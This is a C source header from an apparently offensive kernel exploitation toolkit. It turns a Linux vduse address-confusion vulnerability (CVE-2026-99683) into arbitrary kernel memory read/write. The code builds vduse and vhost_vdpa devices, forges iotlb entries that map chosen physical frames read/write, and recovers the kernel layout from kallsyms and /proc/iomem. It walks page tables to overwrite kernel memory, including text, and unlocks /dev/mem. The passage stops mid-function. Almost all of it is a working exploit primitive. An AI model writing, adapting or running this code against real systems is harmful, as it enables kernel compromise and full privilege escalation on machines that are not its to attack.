/* CVE-2026-99683 (vduse VA/PA confusion) as an lmmapper read/write source.
 *
 * vduse_domain_get_coherent_page() treats an iotlb entry's map->addr as a
 * physical address, but vhost_vdpa_va_map() stores a *userspace* address
 * there. Faulting the vduse domain file therefore maps whatever physical
 * frame the caller names, read/write. The domain file is only handed out for
 * an iotlb entry whose backing file is the domain itself, and only a virtio
 * driver produces such entries, while only vhost_vdpa produces VA-valued
 * ones - hence the rebind in open().
 *
 * Kernel virtual addresses are translated to physical ones before use: the
 * kernel image is a contiguous blob, so its VA-PA delta is recovered once
 * from /proc/iomem plus a symbol, and anything outside it is reached by
 * walking the page tables through that same mapping.
 */

#ifndef LMM_VDUSE_H
#define LMM_VDUSE_H
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif

#include "lmm_rw.h"
#include "rw_devmem.h"
#include "lmm_symbols.h"
#include "lmm_log.h"
#include "live_internal.h"

#include <cpuid.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/vduse.h>
#include <linux/vhost.h>
#include <linux/vhost_types.h>
#include <poll.h>
#include <pthread.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <dirent.h>
#include <execinfo.h>
#include <signal.h>
#include <sys/mman.h>
#include <setjmp.h>
#include <sys/stat.h>
#include <sys/sysmacros.h>
#include <unistd.h>

/* Older uapi headers spell the two API-v1 fields as trailing entries of
 * reserved[]; indexing works against either spelling. */
#define VDUSE_CFG_NGROUPS (config.reserved[0])
#define VDUSE_CFG_NAS (config.reserved[1])

#define LMM_VDUSE_PAGE 4096ULL
#define LMM_WINDOW_MASK ((1ULL << 32) - 1)
/* Below the domain bounce size a fault is served from the bounce array,
 * which only a DMA mapping fills; above it the fault consults the
 * iotlb, which is what an installed entry feeds. */
#define LMM_VDUSE_IOVA (128ULL << 20)

/* Where the physical-address window is placed. It must sit at the address it
 * names, because the mapping is derived from uaddr itself. */
#define LMM_VDUSE_WINDOW_VA (0ULL)

struct vduse_state {
    int ctl_fd;
    int dev_fd;
    int vhost_fd;
    int domain_fd;
    uint64_t domain_iova;
    int vdev_major;
    char name[32];
    char vdev_node[64];
    bool vdev_node_made;
    pthread_t server;
    volatile bool serving;
    bool server_up;
    uint64_t delta;      /* kernel image VA minus PA */
    uint64_t image_base; /* first kernel image VA we trust */
    uint64_t image_end;
    uint64_t probe_at;   /* physical address read back during setup */
    uint64_t window_va;  /* where the address window actually landed */
    int window_fd;       /* shared file backing the address window */
    void *window;        /* mapping whose VA range stands in for physical */
    size_t window_size;
    uint64_t pgd_va;     /* page-table root */
    uint64_t top;        /* top-level page table */
    uint64_t physical_mask;
    uint64_t page_offset; /* direct map base */
    uint64_t vmemmap_base;/* start of the struct page array */
    uint64_t pgdir_shift;
    /* The read source the interface was opened with, borrowed rather than
     * owned. It answers reads for kernel virtual addresses, so the layout
     * discovery and every page-table walk below go through it instead of
     * faulting the domain, which leaves the primitive doing the one thing
     * nothing else can: writing. */
    const struct lmm_rw_ops *reader;
    void *reader_state;
    uint64_t scratch;/* direct-map address of the executable scratch page */
    uint64_t mapped_frame;/* frame currently installed in the slot */
    bool mapped_valid;
    bool ready;
    /* Once /dev/mem has been unlocked it carries the transfers instead: it
     * reaches memory through the direct map with no virtual area involved, so
     * nothing is added to or removed from a page's reverse mapping. The
     * vulnerable mapping is then used only to bring it up. */
    struct lmm_devmem *devmem;
};

static struct vduse_state *g_vduse;

/* ---- control-message responder ------------------------------------------ */

static void *responder(void *arg)
{
    struct vduse_state *st = arg;
    struct vduse_dev_request request;
    struct vduse_dev_response response;

    /* Wait before reading. A blocking read here would sit in the kernel until
     * the next request arrived, so the thread would not notice that it had
     * been asked to stop until then, and the teardown that joins it would wait
     * just as long. */
    while (st->serving) {
        struct pollfd pollfd = { .fd = st->dev_fd, .events = POLLIN };
        int ready = poll(&pollfd, 1, 100);

        if (ready < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (ready == 0) continue;
        {
            ssize_t got = read(st->dev_fd, &request, sizeof request);

            if (got != (ssize_t)sizeof request) break;
            memset(&response, 0, sizeof response);
            response.request_id = request.request_id;
            response.result = VDUSE_REQ_RESULT_OK;
            if (write(st->dev_fd, &response, sizeof response) < 0) break;
        }
    }
    return NULL;
}

/* ---- kernel virtual to physical translation ----------------------------- */

/* A fault whose backing page never arrives leaves the mapping unmapped, and
 * touching it raises SIGBUS. Guard reads so a miss is reported, not fatal. */
static sigjmp_buf lmm_bus_jump;
static volatile sig_atomic_t lmm_bus_armed;

static void lmm_vduse_terminate(int signal_number);

static void lmm_bus_handler(int signal_number)
{
    (void)signal_number;
    if (lmm_bus_armed) siglongjmp(lmm_bus_jump, 1);
}

/* A crash inside the frame access is far easier to read with a backtrace than
 * as a bare exit status, and it costs nothing when nothing goes wrong. The
 * device still has to be released: a run that dies here otherwise leaves its
 * vdpa device behind for ever. */
static void lmm_fault_handler(int signal_number, siginfo_t *info, void *context)
{
    void *stack[32];
    int depth;

    (void)info;
    (void)context;
    depth = backtrace(stack, 32);
    fprintf(stderr, "[!] signal %d\n", signal_number);
    backtrace_symbols_fd(stack, depth, STDERR_FILENO);
    lmm_vduse_release();
    _exit(128 + signal_number);
}

/* Remove a device left over from an earlier run.
 *
 * Teardown cannot be the only defence: a run that is killed outright, oopses,
 * or is stopped by a signal we do not handle never reaches it, and the device
 * outlives the process. Names are derived from the pid, so a stale one can even
 * collide with the next run's and make creation fail. Sweeping at startup makes
 * accumulation impossible however the previous run ended. */
static void sweep_stale_devices(const char *own_name)
{
    DIR *directory = opendir("/sys/bus/vdpa/devices");
    struct dirent *entry;
    int control = -1;
    int removed = 0;

    if (!directory) return;
    while ((entry = readdir(directory)) != NULL) {
        char command[192];

        if (entry->d_name[0] != 'l' || entry->d_name[1] != 'm' || entry->d_name[2] != 'm')
            continue;
        /* Never take away the device a concurrent run is using. */
        if (own_name && !strcmp(entry->d_name, own_name)) continue;
        /* Both halves are needed, in this order, and neither alone is enough:
         * the bus entry is removed by the netlink message, while the vduse
         * instance and the /dev/vduse node that goes with it only disappear
         * when the instance is destroyed. Releasing a live device does the
         * same two things for the same reason. */
        snprintf(command, sizeof command, "timeout 5 vdpa dev del %s >/dev/null 2>&1", entry->d_name);
        /* The result does not matter: a name with no bus entry simply fails,
         * and the destroy below still has to run. */
        if (system(command)) { }
        if (control < 0) control = open("/dev/vduse/control", O_RDWR | O_CLOEXEC);
        if (control >= 0) ioctl(control, VDUSE_DESTROY_DEV, entry->d_name);
        removed++;
    }
    if (control >= 0) close(control);
    closedir(directory);

    /* A node whose instance is already gone is invisible to the bus scan
     * above, so clear those separately. */
    directory = opendir("/dev/vduse");
    if (!directory) return;
    while ((entry = readdir(directory)) != NULL) {
        char path[128];

        if (entry->d_name[0] != 'l' || entry->d_name[1] != 'm' || entry->d_name[2] != 'm')
            continue;
        if (own_name && !strcmp(entry->d_name, own_name)) continue;
        snprintf(path, sizeof path, "/dev/vduse/%s", entry->d_name);
        if (control < 0) control = open("/dev/vduse/control", O_RDWR | O_CLOEXEC);
        if (control >= 0) ioctl(control, VDUSE_DESTROY_DEV, entry->d_name);
        unlink(path);
        removed++;
    }
    if (control >= 0) close(control);
    closedir(directory);
    if (removed) lmm_progress("removed %d stale vduse device%s", removed, removed == 1 ? "" : "s");
}

/* Release the device on termination too, otherwise a killed run leaves one
 * behind and the vdpa netlink mutex eventually wedges. */
static void lmm_vduse_terminate(int signal_number)
{
    (void)signal_number;
    lmm_vduse_release();
    _exit(1);
}


/* Largest physical address that holds system RAM, per /proc/iomem. */
static uint64_t highest_ram_end(void)
{
    FILE *iomem = fopen("/proc/iomem", "r");
    char line[256];
    uint64_t end = 0;

    if (!iomem) return 0;
    while (fgets(line, sizeof line, iomem)) {
        char *colon = strchr(line, ':');
        unsigned long start, stop;

        if (!colon) continue;
        if (sscanf(line, " %lx-%lx", &start, &stop) != 2) continue;
        /* The label carries the trailing newline from fgets(). */
        if (strncmp(colon + 1, " System RAM", 11) != 0) continue;
        if (stop > end) end = stop;
    }
    fclose(iomem);
    return end + 1;
}

static int read_physical(struct vduse_state *st, uint64_t physical,
                         void *destination, size_t size);
static int read_kernel(struct vduse_state *st, uint64_t address,
                       void *destination, size_t size);

/* x86-64 page table entry bits. */
#define LMM_PTE_PRESENT UINT64_C(1)
#define LMM_PTE_WRITABLE UINT64_C(2)
#define LMM_PTE_LARGE UINT64_C(0x80)
#define LMM_PTE_NX UINT64_C(0x8000000000000000)
/* Marks a directory entry that describes one large page instead of a table. */
#define LMM_PTE_LARGE_PAGE UINT64_C(1) << 7

/* Read one page table entry for a kernel address by walking the same tables
 * the CPU does. The backend needs this to tell a writable, non-executable
 * page from one that is either. */
static int read_kernel_pte(struct vduse_state *st, uint64_t address, uint64_t *entry_out)
{
    static const unsigned shifts[5] = {48, 39, 30, 21, 12};
    uint64_t table = st->top;

    for (int level = st->pgdir_shift == 48 ? 0 : 1; level < 5; level++) {
        uint64_t location = table + ((address >> shifts[level] & 0x1ff) * 8);
        uint64_t entry = 0;
        int result;

        /* The table is named by a virtual address already, so it can be read
         * as one; translating it to a physical frame first was only ever
         * needed because the primitive is indexed by frame. */
        result = read_kernel(st, location, &entry, sizeof entry);

        if (result) {
            return result;
        }
        if (!(entry & LMM_PTE_PRESENT)) return -EFAULT;
        if (level == 4) {
            *entry_out = entry;
            return 0;
        }
        if ((level == 2 || level == 3) && (entry & LMM_PTE_LARGE)) {
            *entry_out = entry;
            return 0;
        }
        table = st->page_offset + (entry & st->physical_mask);
    }
    return -EFAULT;
}

/* Read kernel memory by virtual address. kcore takes the address as it is,
 * so a caller holding a virtual address no longer has to translate it to a
 * physical frame first. Where kcore describes a segment by virtual address
 * alone its answer can be stale, and those addresses fall back to the
 * primitive, which translates every time. */
static int read_kernel(struct vduse_state *st, uint64_t address,
                       void *destination, size_t size)
{
    if (st->reader && lmm_rw_kcore_covers(st->reader, st->reader_state, address))
        return st->reader->read(st->reader_state, address, destination, size);

    /* Two address spaces can reach the same byte. A direct-map alias is
     * converted by removing the direct map base, a kernel image address by
     * removing the image delta, and the two are not interchangeable: getting
     * them the wrong way round names a frame the device cannot map, which the
     * kernel reports as EFAULT out of find_vma.
     *
     * Which one applied used to depend on whether kcore was installed, so
     * under --read=vduse every address took the image branch and any walk that
     * reached a page table through its direct-map alias failed. It looked
     * sound because the first table is named by a symbol rather than an alias,
     * and the walk then stayed on frames that were already mapped. */
    if (st->page_offset && address >= st->page_offset &&
        (!st->vmemmap_base || address < st->vmemmap_base))
        return read_physical(st, address - st->page_offset, destination, size);
    return read_physical(st, address - st->delta, destination, size);
}

/* Physical span of a named section of the kernel image, per /proc/iomem. */
static int kernel_section_span(const char *label, uint64_t *low, uint64_t *high)
{
    size_t label_length = strlen(label);
    FILE *iomem = fopen("/proc/iomem", "r");
    char line[256];
    uint64_t start = 0, stop = 0;

    if (!iomem) return -ENOENT;
    while (fgets(line, sizeof line, iomem)) {
        char *colon = strchr(line, ':');
        unsigned long first, last;

        if (!colon) continue;
        if (sscanf(line, " %lx-%lx", &first, &last) != 2) continue;
        if (strncmp(colon + 1, label, label_length) != 0) continue;
        if (!start) start = first;
        if (last > stop) stop = last;
    }
    fclose(iomem);
    if (!start || stop <= start) return -ENOENT;
    *low = start & ~4095ULL;
    *high = stop;
    return 0;
}

static int map_frame(struct vduse_state *st, uint64_t physical,
                     uint64_t *iova_out);
static int mapped_read(struct vduse_state *st, uint64_t iova,
                       uint64_t offset, void *dest, size_t size);


/* Read bytes from the on-disk kernel image at a file offset. */

/* A kernel's virtual address does not equal its file offset, so resolve the
 * offset through the load segments rather than assuming identity. */

/* Recover the kernel image VA-PA delta. The kernel is loaded as one
 * contiguous blob, so a single pair of coordinates fixes the whole image.
 * Lockdown masks /proc/iomem to zeros, so the physical load address is
 * recovered by searching physical memory for the image's own text. */
/* Point the iotlb at one physical frame and return the slot it occupies.
 *
 * The order of the four messages matters. Opening the batch is what makes an
 * address space exist, so an invalidate sent before it finds nothing to act
 * on and is refused; and the slot has to be emptied before it is refilled,
 * because once a batch is committed the device keeps owning the range and an
 * update over a range it still holds is rejected. */
static int map_frame(struct vduse_state *st, uint64_t physical,
                     uint64_t *iova_out)
{
    /* Installing an entry costs four round trips and the frame does not
     * change between consecutive reads of the same page table, so keep the
     * current one and only re-install when the target actually differs. */
    uint64_t frame = physical & ~((uint64_t)LMM_VDUSE_PAGE - 1);

    if (st->mapped_valid && st->mapped_frame == frame) {
        *iova_out = LMM_VDUSE_IOVA;
        return 0;
    }

    struct {
        __u32 type;
        __u32 asid;
        struct vhost_iotlb_msg msg;
    } message;
    /* The slot is the frame itself. Below the domain bounce size a fault is
     * served from the bounce array rather than from the iotlb, so the slot
     * has to sit above it for an installed entry to be what resolves. */
    /* The slot has to sit above the domain bounce size. Below it a fault is
     * answered from the bounce array, which only a DMA mapping fills, so an
     * installed entry would never be consulted and the frame would not
     * resolve no matter what it named. The frame is chosen by the address we
     * put in the entry, not by the slot, so the two are independent. */
    uint64_t iova = LMM_VDUSE_IOVA;

    /* Opening the batch also allocates the address space. */
    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.type = VHOST_IOTLB_BATCH_BEGIN;
    if (write(st->vhost_fd, &message, sizeof message) < 0) {
        return -errno;
    }

    /* Empty the slot now that there is somewhere to empty it into. */
    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.type = VHOST_IOTLB_INVALIDATE;
    message.msg.iova = iova;
    message.msg.size = LMM_VDUSE_PAGE;
    if (write(st->vhost_fd, &message, sizeof message) < 0) {
        lmm_progress("map_frame: invalidate failed: %s", strerror(errno));
        return -errno;
    }

    /* The domain fault resolves the page as
     *     pfn_to_page((map->addr + iova - map->start) >> PAGE_SHIFT)
     * and the entry is installed with map->start == iova, so that reduces to
     * uaddr >> PAGE_SHIFT. The address still has to resolve through
     * find_vma(), so it is expressed relative to the window. */
    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.iova = iova;
    message.msg.size = LMM_VDUSE_PAGE;
    message.msg.perm = VHOST_ACCESS_RW;
    message.msg.type = VHOST_IOTLB_UPDATE;
    message.msg.uaddr = (uint64_t)(uintptr_t)st->window + physical;    {
        ssize_t written = write(st->vhost_fd, &message, sizeof message);

        if (written < 0) {
            lmm_progress("map_frame: update failed: %s (iova=0x%llx uaddr=0x%llx)", strerror(errno),
                (unsigned long long)message.msg.iova, (unsigned long long)message.msg.uaddr);
            return -errno;
        }
    }

    /* Closing the batch is what hands the entry to the device. */
    memset(&message, 0, sizeof message);
    message.type = VHOST_IOTLB_MSG_V2;
    message.msg.type = VHOST_IOTLB_BATCH_END;
    if (write(st->vhost_fd, &message, sizeof message) < 0) {
        lmm_progress("map_frame: batch_end failed: %s", strerror(errno));
        return -errno;
    }

    st->mapped_frame = frame;
    st->mapped_valid = true;
    *iova_out = iova;
    return 0;
}

/* Install the entry for one physical frame and read from it. The domain file
 * is indexed by the entry's iova, so the position within the frame is added
 * separately. */
/* Read a kernel variable by address, preferring kcore.
 *
 * The three values read here are needed before the image translation exists,
 * so historically each was converted to a physical frame by hand and read
 * through the primitive. kcore performs the same translation from its own
 * program headers, and using it has two effects: the read is a pread rather
 * than an iotlb install plus a mapping, and - more importantly - no page is
 * faulted through the domain file yet. A fault there calls get_page() on
 * whatever frame the address names, and a frame the slab allocator owns makes
 * the kernel warn. Deriving the frame is kept as the fallback, because
 * --read=primitive leaves st->reader unset and must keep working. */
static int read_variable(struct vduse_state *st, uint64_t address, uint64_t frame,
                         void *destination, size_t size) {
    if (st->reader && lmm_rw_kcore_covers(st->reader, st->reader_state, address)) {
        lmm_progress("reading 0x%llx through kcore", (unsigned long long)address);
        return st->reader->read(st->reader_state, address, destination, size);
    }
    return read_physical(st, frame, destination, size);
}

static int read_physical(struct vduse_state *st, uint64_t physical,
                         void *destination, size_t size)
{
    uint64_t iova = 0;


    /* /dev/mem reaches the same frame through the direct map and needs no
     * virtual area, so once it is unlocked the vulnerable mapping is not
     * involved in reads at all. */
    if (st->devmem) {
        int r = lmm_devmem_read(st->devmem, physical, destination, size);
        if (r < 0) lmm_progress("read_physical: devmem read failed rc=%d", r);
        return r;
    }

    {
        int mapped = map_frame(st, physical, &iova);

        if (mapped < 0) {
            lmm_progress("read_physical: map_frame failed rc=%d (physical=0x%llx)", mapped,
                (unsigned long long)physical);
            return -EIO;
        }
    }

    /* The domain file is indexed by the slot the entry occupies, and the
     * frame's own position inside that slot is added on top. */
    return mapped_read(st, iova, physical & (LMM_VDUSE_PAGE - 1),
                       destination, size);
}

/* Read through the frame currently mapped at iova. */
static int mapped_read(struct vduse_state *st, uint64_t iova,
                       uint64_t offset, void *dest, size_t size)
{
    void *mapping;
    int failed;

    /* The domain file is indexed by the iova the entry was installed at, and
     * the caller's offset within the frame is added on top. */
    /* Round down to a frame boundary: mapping at an unaligned iova would give
     * a mapping shorter than the offset added to it. */
    void *base;
    {
        uint64_t frame = iova & ~((uint64_t)LMM_VDUSE_PAGE - 1);

        base = mmap(NULL, LMM_VDUSE_PAGE, PROT_READ | PROT_WRITE,
                    MAP_SHARED, st->domain_fd, (off_t)frame);
        if (base == MAP_FAILED) {
            lmm_progress("mapped_read: mmap failed %s (domain_fd=%d frame=0x%llx)", strerror(errno),
                st->domain_fd, (unsigned long long)frame);
            return -errno;
        }
        mapping = (char *)base + (iova - frame) + offset;
    }

    /* A frame the domain cannot resolve raises SIGBUS on first touch. Without
     * a guard the kernel would re-deliver it forever. */
    lmm_bus_armed = 1;
    failed = sigsetjmp(lmm_bus_jump, 1) != 0;
    if (!failed) memcpy(dest, mapping, size);
    lmm_bus_armed = 0;

    munmap(base, LMM_VDUSE_PAGE);
    if (failed) lmm_progress("mapped_read: SIGBUS touching iova 0x%llx", (unsigned long long)iova);
    return failed ? -EIO : 0;
}

static int translate_boot(struct vduse_state *st)
{
    /* Every slot must name a symbol that exists on every kernel. */
    const char *const wanted[LMM_SYM_COUNT] = {
        [0] = "_stext",
        [1] = "init_top_pgt",
        [2] = "page_offset_base",
        [3] = "_stext",
        [4] = "init_top_pgt",
        [5] = "page_offset_base",
        [6] = "_stext",
        [7] = "init_top_pgt",
        [8] = "page_offset_base",
        [9] = "_stext",
        [10] = "vmemmap_base",
    };
    /* LMM_SYM_VMEMMAP_BASE, filled below, lets vmemmap addresses be told
     * apart from direct-map ones. */
    uint64_t found[LMM_SYM_COUNT] = {0};
    uint64_t text_va, pgd, page_offset;
    uint64_t physical = 0;

    /* kallsyms is the only address source that survives on a stock target;
     * a confidentiality lockdown zeroes it, in which case there is nothing
     * left to work with. */
    for (size_t i = 0; i < LMM_SYM_COUNT; i++) {
        if (wanted[i] && lmm_kallsyms_resolve(NULL, wanted[i], &found[i])) {
            lmm_progress("cannot resolve %s from kallsyms", wanted[i]);
            return -1;
        }
    }
    if (!found[0] || !found[1] || !found[2]) {
        lmm_progress("kallsyms is missing the symbols needed to start");
        return -1;
    }

    text_va = found[0];
    pgd = found[1];
    page_offset = found[2];
    if (!text_va || !pgd) { lmm_progress("image is missing required symbols"); return -1; }

    /* Lockdown may hide this, but when it is readable it names the image. */
    {
        FILE *iomem = fopen("/proc/iomem", "r");
        char line[256];

        while (iomem && fgets(line, sizeof line, iomem)) {
            unsigned long start, end;

            /* Match the label literally: " %lx-%lx : %255[^\n]" would also
             * accept the leading "Reserved" line, whose start is zero. */
            if (strncmp(strchr(line, ':') ? strchr(line, ':') + 1 : "",
                        " Kernel code", 12) == 0 &&
                sscanf(line, " %lx-%lx", &start, &end) == 2) {
                physical = start;
                break;
            }
        }
        if (iomem) fclose(iomem);
    }
    if (!physical) {
        lmm_progress("could not locate the kernel image in physical memory");
        return -1;
    }
    lmm_note("kernel image at physical 0x%llx", (unsigned long long)physical);

    st->image_base = text_va;
    st->delta = text_va - physical;
    st->pgd_va = pgd;
    st->top = pgd;
    {
        unsigned eax = 0, ebx = 0, ecx = 0, edx = 0;

        __cpuid(0x80000008, eax, ebx, ecx, edx);
        st->physical_mask = ((UINT64_C(1) << (eax & 0xff)) - 1) &
                            ~(UINT64_C(4096) - 1);
    }

    /* page_offset_base holds the first direct-map address; the symbol's own
     * address is not the base, so read the value it stores. The image is
     * already mapped at this point, so the read needs no translation. */
    /* page_offset_base stores the first direct-map address; the symbol's own
     * address is not the base, so read the value it holds. */
    {
        uint64_t base = 0;
        uint64_t frame = physical + (page_offset - text_va);

        int probe = read_variable(st, page_offset, frame, &base, sizeof base);

        if (probe < 0 || !base) base = page_offset;
        st->page_offset = base;
        lmm_note("direct map starts at 0x%llx", (unsigned long long)base);
    }

    /* Reading a string whose contents are known checks the whole chain: the
     * symbol resolution, the image offset and the page table walk together.
     * It costs one read, and a wrong answer here would otherwise surface much
     * later as a module that will not run. */
    {
        uint64_t banner = 0;

        if (lmm_kallsyms_resolve(NULL, "linux_banner", &banner) == 0 && banner) {
            uint64_t frame = physical + (banner - text_va);
            unsigned char text[16] = {0};

            if (read_variable(st, banner, frame, text, sizeof text) == 0 &&
                !memcmp(text, "Linux version ", 14))
                lmm_note("kernel image verified at 0x%llx", (unsigned long long)physical);
            else
                lmm_progress("kernel image did not verify at 0x%llx", (unsigned long long)physical);
        }
    }

    /* vmemmap_base marks the start of the struct page array, which lets
     * direct-map addresses be told apart from vmalloc and vmemmap ones. */
    {
        uint64_t vmemmap = 0;
        uint64_t frame = physical + (found[10] - text_va);

        if (read_variable(st, found[10], frame, &vmemmap, sizeof vmemmap) == 0 &&
            vmemmap) {
            st->vmemmap_base = vmemmap;
            lmm_note("vmemmap starts at 0x%llx", (unsigned long long)vmemmap);
        }
    }

    /* Bound the image fast path by the extent the kernel actually owns.
     * /proc/iomem names the kernel's own resources and is not gated by
     * lockdown, so it works on a stock target with no vmlinux at all. */
    {
        uint64_t low = 0, high = 0;
        FILE *iomem = fopen("/proc/iomem", "r");
        char line[256];

        while (iomem && fgets(line, sizeof line, iomem)) {
            char *label = strchr(line, ':');
            unsigned long start, end;

            if (!label || sscanf(line, " %lx-%lx", &start, &end) != 2) continue;
            if (strncmp(label + 1, " Kernel code", 12) &&
                strncmp(label + 1, " Kernel data", 12) &&
                strncmp(label + 1, " Kernel rodata", 14) &&
                strncmp(label + 1, " Kernel BSS", 11))
                continue;
            if (!low || start < low) low = start;
            if (end > high) high = end;
        }
        if (iomem) fclose(iomem);
        /* The resources are physical, and the image is contiguous, so their
         * span is the image's size whatever the virtual addresses are. */
        if (low && high > low) {
            st->image_end = text_va + (high - low);
            lmm_note("image extent 0x%llx bytes", (unsigned long long)(high - low));
        } else {
            st->image_end = text_va + (32ULL << 30);
            lmm_progress("using a conservative image extent");
        }
    }
    lmm_note("kernel image va 0x%llx found at pa 0x%llx",
       (unsigned long long)text_va, (unsigned long long)physical);
    return 0;
}


/* Translate one kernel virtual address to a physical frame. The kernel image
 * is contiguous so the boot-time delta covers it; everything else is reached
 * by walking the page tables, whose root is itself inside the image. */
static int va_to_pa(struct vduse_state *st, uint64_t address, uint64_t *pa_out)
{
    uint64_t table_pa = st->pgd_va - st->delta;



    /* The kernel image is mapped one-to-one at its physical load address. */
    if (address >= st->image_base && address < st->image_end) {
        *pa_out = address - st->delta;
        return 0;
    }

    /* Direct-map addresses run from page_offset_base up to vmemmap_base;
     * at or above vmemmap_base sit the struct page array and vmalloc. */
    if (address >= st->page_offset &&
        (!st->vmemmap_base || address < st->vmemmap_base)) {
        uint64_t physical = address - st->page_offset;

        if (physical >= st->window_size) {
            return -ERANGE;
        }
        *pa_out = physical;
        return 0;
    }

    /* Otherwise walk the page tables. Each entry is read through the
     * virtual address of the table that holds it: the top one by the address
     * the kernel gives for it, the rest through the direct-map alias of the
     * frame the entry above named. */
    for (int level = 3; level >= 0; level--) {
        uint64_t slot = 0;
        uint64_t index = (address >> (12 + 9 * (unsigned)level)) & 0x1ff;
        uint64_t table_va = level == 3 ? st->pgd_va
                                       : st->page_offset + table_pa;

        if (read_kernel(st, table_va + index * 8, &slot, sizeof slot) < 0) {
            return -EIO;
        }
        if (!(slot & 1)) {
            return -EINVAL;
        }


        /* The page-size bit lives inside the low twelve bits, which also
         * carry the permission and status flags, so it has to be read before
         * those are stripped rather than after: testing a bit of the masked
         * value would be testing part of the physical address. */
        bool large = (slot & LMM_PTE_LARGE_PAGE) != 0;

        /* Keep the physical address field; the next index comes from the
         * virtual address, not from this entry. */
        slot &= ((uint64_t)1 << 52) - 1;
        slot &= ~0xfffULL;

        if (level == 0) {
            *pa_out = (slot & ~0xfffULL) | (address & 0xfff);
            return 0;
        }
        /* Only a directory entry can describe a large page; the leaf carries
         * no such bit. */
        if (level > 0 && large) {
            unsigned shift = 12 + 9 * (unsigned)level;

            *pa_out = slot | (address & ((1ULL << shift) - 1));
            return 0;
        }
        table_pa = slot;
    }
    return -EINVAL;
}

/* ---- the lmm_rw operations ---------------------------------------------- */

static int transfer(void *state, uint64_t address, void *buffer, size_t size,
                    bool writing)
{
    struct vduse_state *st = state;
    size_t done = 0;


    while (done < size) {
        uint64_t physical = 0;
        uint64_t iova = 0;
        size_t chunk = size - done;
        void *target = (char *)buffer + done;


        {
            int rc = va_to_pa(st, address + done, &physical);

            if (rc < 0) return -EINVAL;
        }

        /* The vulnerable handler calls pfn_to_page() unchecked, so an address
         * beyond physical RAM would fault on a bogus struct page. */
        if (physical >= st->window_size) return -ERANGE;

        /* One access may not straddle a frame boundary. */
        {
            size_t to_page = LMM_VDUSE_PAGE -
                             (physical & (LMM_VDUSE_PAGE - 1));

            if (to_page < chunk) chunk = to_page;
        }

        /* With /dev/mem unlocked the transfer never touches the domain, so no
         * page gains or loses a reverse-mapping entry on our account. */
        if (st->devmem) {
            {
            int rc = writing ? lmm_devmem_write(st->devmem, physical, target, chunk)
                             : lmm_devmem_read(st->devmem, physical, target, chunk);

            if (rc) return rc;
            done += chunk;
            continue;
            }
        }

        if (map_frame(st, physical, &iova) < 0)
            return -EIO;

        /* The domain file is indexed by absolute address, so name the frame
         * itself rather than the scratch iova the entry happens to use. */
        if (writing) {
            /* The domain file is indexed by the slot the entry occupies, so
             * the write has to address that slot and add the frame's own
             * position within it. */
            void *mapping = mmap(NULL, LMM_VDUSE_PAGE, PROT_READ | PROT_WRITE,
                                 MAP_SHARED, st->domain_fd, (off_t)iova);
            /* The slot holds the frame the entry names; the position inside
             * that frame is the frame's own offset. */
            uint64_t within = physical & (LMM_VDUSE_PAGE - 1);
            int failed;

            if (mapping == MAP_FAILED) return -errno;
            /* Touch the frame with a load before storing. A load installs a
             * writable page table entry because the mapping allows writes,
             * so the store below then needs no fault of its own. That
             * matters: the kernel's shared-fault path dirties the page and
             * reads its mapping, which for a slab-backed frame still holds
             * a list pointer rather than an address_space, and dereferencing
             * that pointer is what would fault. */
            {
                unsigned char *at = (unsigned char *)mapping + within;

                lmm_bus_armed = 1;
                if (sigsetjmp(lmm_bus_jump, 1) == 0) {
                    volatile unsigned char peek = at[0];

                    (void)peek;
                    lmm_bus_armed = 0;
                } else {
                    lmm_bus_armed = 0;
                    munmap(mapping, LMM_VDUSE_PAGE);
                    return -EIO;
                }
            }
            /* A frame the domain cannot resolve raises SIGBUS on first
             * touch, so the store needs the same guard the read has. */
            lmm_bus_armed = 1;
            failed = sigsetjmp(lmm_bus_jump, 1) != 0;
            if (!failed) {
                unsigned char *dst = (unsigned char *)mapping + within;

                /* A load through this same mapping separates a failure of
                 * the store from a failure of the mapping itself. */
                lmm_bus_armed = 1;
                if (sigsetjmp(lmm_bus_jump, 1) == 0) {
                    dst[0] = ((const unsigned char *)target)[0];
                    lmm_bus_armed = 0;
                    for (size_t i = 1; i < chunk; i++)
                        dst[i] = ((const unsigned char *)target)[i];
                } else {
                    lmm_bus_armed = 0;
                    failed = 1;
                }
            }
            lmm_bus_armed = 0;
            munmap(mapping, LMM_VDUSE_PAGE);
            if (failed) {
                return -EIO;
            }
        } else {
            int rc = mapped_read(st, iova, physical & (LMM_VDUSE_PAGE - 1),
                                 target, chunk);
            if (rc < 0) return -EIO;
        }
        done += chunk;
    }
    return 0;
}

static int vduse_read(void *state, uint64_t address, void *destination,
                      size_t size)
{
    return transfer(state, address, destination, size, false);
}

static int vduse_write(void *state, uint64_t address, const void *source,
                       size_t size)
{
    return transfer(state, address, (void *)source, size, true);
}

static void vduse_close(void *state)
{
    struct vduse_state *st = state;

    if (!st) return;
    if (st->devmem) {
        struct lmm_devmem *device = st->devmem;

        /* Stop routing through /dev/mem before putting the words back. One of
         * them is kernel text, which /dev/mem cannot write because the
         * direct-map alias of a read-only page is read-only, so the restore
         * has to travel the vulnerable mapping instead. */
        st->devmem = NULL;
        lmm_devmem_restore(device);
        lmm_devmem_release(device);
    }
    lmm_vduse_release();
    free(st);
}

static const struct lmm_rw_ops vduse_ops = {
    .read = vduse_read,
    .write = vduse_write,
    .close = vduse_close,
};

/* ---- teardown ----------------------------------------------------------- */

void lmm_vduse_release(void)
{
    struct vduse_state *st = g_vduse;

    if (!st) return;
    g_vduse = NULL;

    /* Keep the responder alive across the closes: tearing the vhost device
     * down makes the kernel ask the device questions, and a closed dev_fd
     * leaves those questions unanswered. */
    if (st->window) munmap(st->window, st->window_size);
    if (st->window_fd >= 0) close(st->window_fd);
    if (st->vhost_fd >= 0) close(st->vhost_fd);
    if (st->domain_fd >= 0) close(st->domain_fd);
    if (st->dev_fd >= 0) close(st->dev_fd);

    st->serving = false;
    if (st->server_up) pthread_join(st->server, NULL);

    if (st->vdev_node_made) unlink(st->vdev_node);

    if (st->ctl_fd >= 0) {
        char command[128];

        snprintf(command, sizeof command,
